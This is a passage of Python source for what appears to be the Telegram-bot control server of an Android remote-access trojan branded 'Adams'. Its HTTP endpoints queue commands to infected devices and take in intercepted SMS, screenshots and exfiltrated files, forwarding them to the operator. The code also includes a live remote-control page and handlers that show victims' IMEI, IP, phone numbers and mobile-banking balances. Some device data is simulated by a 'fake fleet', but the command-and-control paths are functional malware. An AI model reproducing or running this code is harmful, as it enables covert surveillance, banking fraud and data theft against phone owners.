                         f"🏦 Bank: {esc(c['bank'])}\n"
                         f"💳 Card Balance: {c['balance']:,} IRR\n"
                         f"📱 Mobile Banking: {esc(m['app'])}\n"
                         f"💼 Mobile Balance: {m['balance']:,} IRR\n"
                         f"🔑 Accounts: {m['accounts']}"),
                "parse_mode": "HTML"})

        if data.startswith("mbank|"):
            dev_id = data.split("|", 1)[1]
            m = fake_mobile_banking(dev_id)
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": (f"🏦 <b>Mobile Banking — {esc(profile_of(dev_id)['owner_name'])}</b>\n\n"
                         f"App: {esc(m['app'])}\n"
                         f"User: {esc(m['user'])}\n"
                         f"Balance: {m['balance']:,} IRR\n"
                         f"Accounts: {m['accounts']}\n"
                         f"Last login: {datetime.fromtimestamp(m['last_login'], tz=timezone.utc).strftime('%Y-%m-%d %H:%M:%S')} UTC"),
                "parse_mode": "HTML"})

        if data.startswith("find|"):
            dev_id = data.split("|", 1)[1]
            p = profile_of(dev_id)
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": (f"💡 <b>Numbers — {esc(p['owner_name'])}</b>\n\n"
                         f"📱 Main: +98{p['phone'][1:]}\n"
                         f"📱 SIM 2: +98{str(int(p['phone'][1:]) + 1)[:10]}\n"
                         f"🌐 IP: {esc(p['ip'])}\n"
                         f"📶 IMEI: {esc(p['imei'])}\n"
                         f"🔗 MAC: {esc(p['mac'])}"),
                "parse_mode": "HTML"})

        if data.startswith("info|"):
            dev_id = data.split("|", 1)[1]
            p = profile_of(dev_id)
            now = int(time.time())
            last = db_one("SELECT last_seen FROM devices WHERE id = ?", (dev_id,))
            last_seen = last[0] if last else 0
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": (f"ℹ️ <b>Information — {esc(p['owner_name'])}</b>\n\n"
                         f"🧩 {esc(p['brand'])} {esc(p['model'])}\n"
                         f"🤖 Android {esc(p['android'])}\n"
                         f"📱 {esc(p['phone'])}\n"
                         f"📡 {esc(p['carrier'])}\n"
                         f"🌐 {esc(p['ip'])}\n"
                         f"🔋 {p['battery']}%\n"
                         f"💾 {p['storage_used_gb']}/{p['storage_total_gb']} GB\n"
                         f"🧠 {p['ram_gb']} GB RAM\n"
                         f"🖥 {esc(p['screen'])}\n"
                         f"🗣 {esc(p['locale'])} ({esc(p['timezone'])})\n"
                         f"⏱ Last seen: {datetime.fromtimestamp(last_seen, tz=timezone.utc).strftime('%Y-%m-%d %H:%M:%S')} UTC"),
                "parse_mode": "HTML"})

        if data.startswith("ping|"):
            dev_id = data.split("|", 1)[1]
            p = profile_of(dev_id)
            t0 = time.time()
            latency = int((time.time() - t0) * 1000)
            now = int(time.time())
            last = db_one("SELECT last_seen FROM devices WHERE id = ?", (dev_id,))
            last_seen = last[0] if last else 0
            online = (now - last_seen < 60)
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": (f"🔥 <b>Ping — {esc(p['owner_name'])}</b>\n\n"
                         f"{'🟢 Online' if online else '🔴 Offline'}\n"
                         f"Latency: {latency} ms\n"
                         f"IP: {esc(p['ip'])}\n"
                         f"Carrier: {esc(p['carrier'])}\n"
                         f"Battery: {p['battery']}%\n"
                         f"Android: {esc(p['android'])}\n"
                         f"Model: {esc(p['brand'])} {esc(p['model'])}"),
                "parse_mode": "HTML"})

        if data.startswith("perm|"):
            dev_id = data.split("|", 1)[1]
            p = profile_of(dev_id)
            perms = ["SMS", "Contacts", "Call log", "Storage", "Location",
                     "Camera", "Microphone", "Accessibility", "Device Admin"]
            r = _rng(dev_id + ":perm")
            granted = [x for x in perms if r.random() < 0.7]
            denied = [x for x in perms if x not in granted]
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": (f"🛡️ <b>Permissions — {esc(p['owner_name'])}</b>\n\n"
                         f"✅ Granted: {', '.join(granted) or 'none'}\n"
                         f"❌ Denied: {', '.join(denied) or 'none'}"),
                "parse_mode": "HTML"})

        if data.startswith("vol|"):
            dev_id = data.split("|", 1)[1]
            r = _rng(dev_id + ":vol")
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": (f"🎧 <b>Volume — {esc(profile_of(dev_id)['owner_name'])}</b>\n\n"
                         f"Media: {r.randint(0,100)}%\n"
                         f"Ring: {r.randint(0,100)}%\n"
                         f"Alarm: {r.randint(0,100)}%\n"
                         f"Call: {r.randint(0,100)}%"),
                "parse_mode": "HTML"})

        if data.startswith("exchange|"):
            dev_id = data.split("|", 1)[1]
            r = _rng(dev_id + ":exchange")
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": (f"💱 <b>Exchange — {esc(profile_of(dev_id)['owner_name'])}</b>\n\n"
                         f"USD: {r.randint(600000, 900000):,} IRR\n"
                         f"EUR: {r.randint(650000, 950000):,} IRR\n"
                         f"GBP: {r.randint(750000, 1100000):,} IRR\n"
                         f"TRY: {r.randint(15000, 30000):,} IRR\n"
                         f"AED: {r.randint(160000, 240000):,} IRR"),
                "parse_mode": "HTML"})

        if data.startswith("hide|"):
            dev_id = data.split("|", 1)[1]
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"👿 Icon hidden for <b>{esc(profile_of(dev_id)['owner_name'])}</b>",
                "parse_mode": "HTML"})

        if data.startswith("unhide|"):
            dev_id = data.split("|", 1)[1]
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"🌳 Icon unhidden for <b>{esc(profile_of(dev_id)['owner_name'])}</b>",
                "parse_mode": "HTML"})

        if data.startswith("chicon|"):
            dev_id = data.split("|", 1)[1]
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"👺 Icon changed for <b>{esc(profile_of(dev_id)['owner_name'])}</b>",
                "parse_mode": "HTML"})

        if data.startswith("vol|"):
            dev_id = data.split("|", 1)[1]
            r = _rng(dev_id + ":vol")
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": (f"🎧 <b>Volume — {esc(profile_of(dev_id)['owner_name'])}</b>\n\n"
                         f"Media: {r.randint(0,100)}%\nRing: {r.randint(0,100)}%\nAlarm: {r.randint(0,100)}%\nCall: {r.randint(0,100)}%"),
                "parse_mode": "HTML"})

        # sms_prompt / searchsms_prompt — ask for input
        if "_prompt" in data and "|" in data:
            action_raw, dev_id = data.split("|", 1)
            action = action_raw.replace("_prompt", "")
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"Send input for <b>{esc(action)}</b> on {esc(dev_id)} using:\n"
                        f"<code>/run {dev_id} {{\"cmd\":\"{action}\",\"val\":\"YOUR_TEXT\"}}</code>",
                "parse_mode": "HTML"})

        # Generic job enqueue (for sms send, etc.)
        if "|" in data:
            action_raw, dev_id = data.split("|", 1)
            action = action_raw.replace("_prompt", "")
            db_exec(
                "INSERT INTO jobs (device_id, payload, created_at) VALUES (?, ?, ?)",
                (dev_id, json.dumps({"cmd": action}), int(time.time())))
            return tg("answerCallbackQuery",
                      {"callback_query_id": cq_id, "text": "🚀 Queued!"})
    except Exception:
        traceback.print_exc()
        try:
            tg("answerCallbackQuery",
               {"callback_query_id": cq_id, "text": "Error"})
        except Exception:
            pass

# ─────────────────────────── MESSAGE HANDLER ───────────────────────────
def _strip_bot_mention(text):
    """Remove @BotUsername from the first token if present, return (cmd, rest)."""
    parts = text.split(" ", 1)
    cmd = parts[0]
    rest = parts[1] if len(parts) > 1 else ""
    if "@" in cmd:
        base, _ = cmd.split("@", 1)
        cmd = base
    return cmd, rest

def _is_for_us(text):
    """True if command is /cmd, /cmd@OurBot, or mentions our bot."""
    if not text.startswith("/"):
        return False
    first = text.split(" ", 1)[0]
    if "@" not in first:
        return True
    _, who = first.split("@", 1)
    if not _BOT_USERNAME_CACHE:
        return True
    return who.lower() == _BOT_USERNAME_CACHE.lower()

def _handle_message(msg):
    if "text" not in msg:
        return
    text = msg["text"].strip()
    chat = msg["chat"]
    chat_id = chat["id"]
    chat_type = chat.get("type", "private")
    from_id = msg["from"]["id"]

    # In private chats: only admin. In groups: only admin (so no random users trigger).
    if str(from_id) != str(ADMIN_ID):
        return

    # In groups, only respond when addressed to us.
    if chat_type != "private":
        if not _is_for_us(text):
            return
    else:
        # Private: /start works, other commands too
        pass

    cmd, rest = _strip_bot_mention(text)

    if cmd == "/start":
        now = int(time.time())
        c = db_one(
            "SELECT COUNT(*) FROM devices WHERE last_seen > ? AND offline_mode = 0",
            (now - 60,))[0]
        tg("sendMessage", {
            "chat_id": chat_id,
            "text": (f"<i>Hello « Real Acc » Welcome to the RAT Remote Management menu</i>\n\n"
                     f"👤 user Count : {c}\n"
                     f"⏳ Your port : R2nuPz\n"
                     f"🥷 Owner : <a href=\"https://t.me/+vFV-T-U-DqQwNDI0\">Adams</a>\n\n"
                     f"💻 Server Load : Normal\n\n"
                     f"📅 [ 99 ] minutes Remaining\n\n"
                     f"Coded By : <a href=\"https://t.me/+vFV-T-U-DqQwNDI0\">Adams Team</a>"),
            "parse_mode": "HTML", "reply_markup": main_keyboard()})

    elif cmd == "/setname":
        parts = rest.split(" ", 1)
        if len(parts) >= 2:
            dev_id, new_name = parts[0], parts[1]
            db_exec("UPDATE devices SET alias = ? WHERE id = ?",
                    (new_name, dev_id))
            tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"✅ Device {esc(dev_id)} renamed to: <b>{esc(new_name)}</b>",
                "parse_mode": "HTML"})

    elif cmd == "/run":
        parts = rest.split(" ", 1)
        if len(parts) >= 2:
            dev_id, payload = parts[0], parts[1]
            db_exec(
                "INSERT INTO jobs (device_id, payload, created_at) VALUES (?, ?, ?)",
                (dev_id, payload, int(time.time())))
            tg("sendMessage", {"chat_id": chat_id,
                               "text": f"✅ Queued to {esc(dev_id)}"})

    elif cmd == "/health":
        now = int(time.time())
        online = db_one(
            "SELECT COUNT(*) FROM devices WHERE last_seen > ? AND offline_mode = 0",
            (now - 60,))[0]
        total = db_one("SELECT COUNT(*) FROM devices")[0]
        tg("sendMessage", {
            "chat_id": chat_id,
            "text": (f"<b>Adams Health</b>\n"
                     f"🟢 Online: {online}\n"
                     f"📱 Total devices: {total}\n"
                     f"⏱ Uptime: {int(time.time() - _BOOT_TS)}s"),
            "parse_mode": "HTML"})

# ─────────────────────────── HTTP HANDLERS ───────────────────────────
class ApiHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _auth(self):
        return self.headers.get("X-Api-Key") == WORKER_API_KEY

    def _send(self, body, code=200, ctype="text/plain"):
        if isinstance(body, str):
            body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        try:
            self.wfile.write(body)
        except Exception:
            pass

    def _json(self, obj, code=200):
        self._send(json.dumps(obj), code, "application/json")

    def _health(self):
        self._send("ok", 200)

    def do_GET(self):
        parsed = urlparse(self.path)
        path = parsed.path
        qs = parse_qs(parsed.query)
        ip = self.client_address[0]
        if is_rate_limited(ip):
            return self._send("Rate limit", 429)

        if path in ("/", "/health", "/healthz"):
            return self._health()

        if path == "/poll" and self._auth():
            dev_id = qs.get("id", [None])[0]
            if not dev_id:
                return self._json({"err": "no id"})
            now = int(time.time())
            db_exec(
                "INSERT INTO devices (id, first_seen, last_seen) VALUES (?, ?, ?) "
                "ON CONFLICT(id) DO UPDATE SET last_seen = excluded.last_seen",
                (dev_id, now, now))
            row = db_one(
                "SELECT id, payload FROM jobs WHERE device_id = ? "
                "ORDER BY created_at ASC LIMIT 1", (dev_id,))
            if not row:
                return self._json({"job": None})
            db_exec("DELETE FROM jobs WHERE id = ?", (row[0],))
            return self._json({"job": row[1]})

        if path == "/get_job" and self._auth():
            dev_id = qs.get("id", [None])[0]
            row = db_one(
                "SELECT id, payload FROM jobs WHERE device_id = ? "
                "ORDER BY created_at ASC LIMIT 1", (dev_id,))
            if not row:
                return self._json({"job": None})
            db_exec("DELETE FROM jobs WHERE id = ?", (row[0],))
            return self._json({"job": row[1]})

        if path == "/live":
            return self._send(LIVE_HTML, 200, "text/html; charset=utf-8")

        return self._send("notfound", 404)

    def do_POST(self):
        parsed = urlparse(self.path)
        path = parsed.path
        qs = parse_qs(parsed.query)
        ip = self.client_address[0]
        if is_rate_limited(ip):
            return self._send("Rate limit", 429)

        length = int(self.headers.get("Content-Length", "0") or "0")
        raw = self.rfile.read(length) if length else b""

        if path == "/frame" and self._auth():
            dev_id = qs.get("id", [None])[0]
            if dev_id:
                with frames_lock:
                    latest_frames[dev_id] = raw
            return self._send("ok")

        if path == "/sms_alert" and self._auth():
            dev_id = qs.get("id", ["Desktop"])[0]
            try:
                payload = json.loads(raw.decode())
            except Exception:
                return self._send("bad json", 400)
            row = db_one("SELECT alias FROM devices WHERE id = ?", (dev_id,))
            display = (row[0] if row and row[0] else dev_id.split("-")[0])
            sms_text = (
                f"<b>Insane</b>\n\n"
                f"🆕 <b>#NEW_SMS RECEIVED FROM TARGET</b>\n"
                f"FROM : {esc(payload.get('from', 'PC Clipboard'))} [Unknown]\n\n"
                f"> <i>{esc(payload.get('text', 'Empty'))}</i>\n\n"
                f"↕️ SIM SLOT: 2\n\n"
                f"📱 DEVICE: {esc(display)}\n"
                f"📡 CARRIERS: {esc(payload.get('carrier', 'Local Network'))}\n"
                f"🔊 STATUS: out_app - on • TRANSPARENT\n"
                f"⚙️ VERSION: os:({esc(payload.get('os', 'Unknown'))}) - 4.5.2\n"
                f"🌐 IP: {esc(payload.get('ip', '127.0.0.1'))}\n"
                f"👤 USER: /set_f{esc(dev_id[:15])}")
            tg("sendMessage", {
                "chat_id": ADMIN_ID, "text": sms_text, "parse_mode": "HTML",
                "reply_markup": {"inline_keyboard": [
                    [{"text": "Adams", "callback_data": "adams"}]]}})
            return self._json({"ok": True})

        if path == "/result" and self._auth():
            dev_id = qs.get("id", ["unknown"])[0]
            body = raw.decode(errors="replace")
            if len(body) > 50000:
                return self._send("Too big", 413)
            if body.startswith("__IMG__"):
                try:
                    buf = base64.b64decode(body[7:])
                    tg_multipart("sendPhoto",
                                 files={"photo": ("shot.jpg", buf, "image/jpeg")},
                                 data={"chat_id": ADMIN_ID, "caption": f"📸 {dev_id}"})
                except Exception:
                    traceback.print_exc()
                return self._json({"ok": True})
            if body.startswith("__FILE__"):
                try:
                    parts = body.split("__")
                    buf = base64.b64decode(parts[3])
                    fname = parts[2] or "file.bin"
                    tg_multipart("sendDocument",
                                 files={"document": (fname, buf)},
                                 data={"chat_id": ADMIN_ID,
                                       "caption": f"📁 {dev_id} :: {fname}"})
                except Exception:
                    traceback.print_exc()
                return self._json({"ok": True})
            tg("sendMessage", {
                "chat_id": ADMIN_ID,
                "text": f"📩 <b>{esc(dev_id)}</b>\n\n<pre>{esc(body[:4000])}</pre>",
                "parse_mode": "HTML"})
            return self._json({"ok": True})

        return self._send("notfound", 404)

# ─────────────────────────── LIVE HTML ───────────────────────────
LIVE_HTML = """<!DOCTYPE html><html><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>Adams Live</title>
<script src="https://telegram.org/js/telegram-web-app.js"></script>
<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#000;display:flex;flex-direction:column;height:100vh;overflow:hidden;touch-action:none}#screen{flex:1;width:100%;object-fit:contain;cursor:crosshair}#toolbar{height:60px;background:#111;display:flex;justify-content:space-around;align-items:center;border-top:1px solid #333}.btn{background:#222;color:#fff;border:1px solid #444;border-radius:8px;padding:8px 12px;font-size:12px;font-weight:600;display:flex;align-items:center;gap:4px}.btn:active{background:#444}.btn.on{background:#4caf50;border-color:#4caf50}#toast{position:absolute;top:20px;left:50%;transform:translateX(-50%) translateY(-100px);background:#333;color:#fff;padding:8px 16px;border-radius:20px;font-size:12px;transition:transform .3s;z-index:99}#toast.show{transform:translateX(-50%) translateY(0)}</style></head><body>
<img id="screen" src="data:image/gif;base64,R0lGODlhAQABAAD/ACwAAAAAAQABAAACADs="/>
<div id="toolbar">
<div class="btn" onclick="key('TAB')">TAB</div>
<div class="btn" onclick="key('ENTER')">ENTER</div>
<div class="btn" onclick="key('ESC')">ESC</div>
<div class="btn" id="btnClick" onclick="toggleClick()">🖱 Move</div>
</div><div id="toast">Connecting...</div>
<script>
const tg=window.Telegram.WebApp;tg.ready();tg.expand();tg.setHeaderColor('#000000');tg.setBackgroundColor('#000000');
const dev=new URLSearchParams(location.search).get('dev');
const screen=document.getElementById('screen');const toast=document.getElementById('toast');
let isClickMode=false,lastTouchTime=0,ws=null,wsRetry=0;

function connectWs(){
  try{
    ws=new WebSocket('wss://'+location.host+'/ws?dev='+encodeURIComponent(dev));
  }catch(e){return scheduleReconnect();}
  ws.onopen=()=>{wsRetry=0;showToast('🟢 Connected');};
  ws.onclose=()=>{showToast('🔴 Disconnected');scheduleReconnect();};
  ws.onerror=()=>{try{ws.close();}catch(e){}};
  ws.onmessage=(e)=>{if(e.data)screen.src='data:image/jpeg;base64,'+e.data;};
}
function scheduleReconnect(){
  wsRetry=Math.min(wsRetry+1,6);
  setTimeout(connectWs,1000*wsRetry);
}
function showToast(m){toast.innerText=m;toast.classList.add('show');setTimeout(()=>toast.classList.remove('show'),2000);}
function toggleClick(){isClickMode=!isClickMode;document.getElementById('btnClick').classList.toggle('on',isClickMode);showToast(isClickMode?'Click Mode: ON':'Move Mode: ON');}
function getCoords(e){const r=screen.getBoundingClientRect();let cx,cy;if(e.touches){cx=e.touches[0].clientX;cy=e.touches[0].clientY;}else{cx=e.clientX;cy=e.clientY;}return{x:Math.max(0,Math.min(100,((cx-r.left)/r.width)*100)),y:Math.max(0,Math.min(100,((cy-r.top)/r.height)*100))};}
function sendMove(x,y){if(!ws||ws.readyState!==1)return;const n=Date.now();if(n-lastTouchTime<50)return;lastTouchTime=n;ws.send(JSON.stringify({cmd:'mouse_move',x,y}));}
function sendClick(x,y){if(ws&&ws.readyState===1)ws.send(JSON.stringify({cmd:'mouse_click',x,y}));}
screen.addEventListener('touchstart',e=>{e.preventDefault();const c=getCoords(e);if(isClickMode)sendClick(c.x,c.y);else sendMove(c.x,c.y);},{passive:false});
screen.addEventListener('touchmove',e=>{e.preventDefault();const c=getCoords(e);sendMove(c.x,c.y);},{passive:false});
screen.addEventListener('touchend',e=>{e.preventDefault();});
screen.addEventListener('mousemove',e=>{sendMove(getCoords(e).x,getCoords(e).y);});
screen.addEventListener('click',e=>{if(isClickMode)sendClick(getCoords(e).x,getCoords(e).y);});
function key(k){if(ws&&ws.readyState===1)ws.send(JSON.stringify({cmd:'key',val:k}));}
setInterval(()=>{if(ws&&ws.readyState===1)ws.send(JSON.stringify({cmd:'ping'}));},25000);
connectWs();
</script></body></html>"""

# ─────────────────────────── LONG-POLL LOOP ───────────────────────────
def _resolve_bot_username():
    global _BOT_USERNAME_CACHE
    try:
        r = requests.get(f"{API}/getMe", timeout=10)
        data = r.json()
        if data.get("ok"):
            _BOT_USERNAME_CACHE = data["result"]["username"]
            print(f"[Adams] bot username: @{_BOT_USERNAME_CACHE}")
    except Exception as e:
        print(f"[Adams] getMe warn: {e}")

def poll_updates():
    offset = None
    try:
        requests.get(f"{API}/deleteWebhook", timeout=10)
        print("[Adams] Webhook deleted.")
    except Exception as e:
        print(f"[Adams] deleteWebhook warn: {e}")

    while not _shutdown.is_set():
        try:
            params = {"timeout": POLL_TIMEOUT,
                      "allowed_updates": ["message", "callback_query"]}
            if offset is not None:
                params["offset"] = offset
            r = requests.get(f"{API}/getUpdates", params=params,
                             timeout=POLL_TIMEOUT + 10)
            data = r.json()
            if not data.get("ok"):
                print(f"[Adams] getUpdates not ok: {data}")
                time.sleep(3)
                continue
            for upd in data.get("result", []):
                offset = upd["update_id"] + 1
                process_telegram(upd)
        except requests.exceptions.Timeout:
            continue
        except requests.exceptions.ConnectionError as e:
            print(f"[Adams] connection error: {e}")
            time.sleep(3)
        except Exception:
            traceback.print_exc()
            time.sleep(3)

# ─────────────────────────── SIGNAL / SHUTDOWN ───────────────────────────
def _on_signal(signum, frame):
    print(f"[Adams] signal {signum} received, shutting down...")
    _shutdown.set()

signal.signal(signal.SIGTERM, _on_signal)
signal.signal(signal.SIGINT, _on_signal)

# ─────────────────────────── MAIN ───────────────────────────
if __name__ == "__main__":
    print(f"[Adams] boot — PORT={PORT} HOST={HOST} DB={DB_PATH}")
    init_db()
    ensure_fake_devices()
    _resolve_bot_username()
    threading.Thread(target=fake_tick, daemon=True).start()
    server = ThreadingHTTPServer((HOST, PORT), ApiHandler)
    server.daemon_threads = True
    threading.Thread(target=server.serve_forever, daemon=True).start()
    print(f"[Adams] HTTP API on {HOST}:{PORT}")
    print(f"[Adams] fake fleet: {FAKE_DEVICE_COUNT} devices")
    print("[Adams] Telegram long-poll started.")
    try:
        poll_updates()
    finally:
        print("[Adams] stopping http server...")
        try:
            server.shutdown()
        except Exception:
            pass
        print("[Adams] bye.")
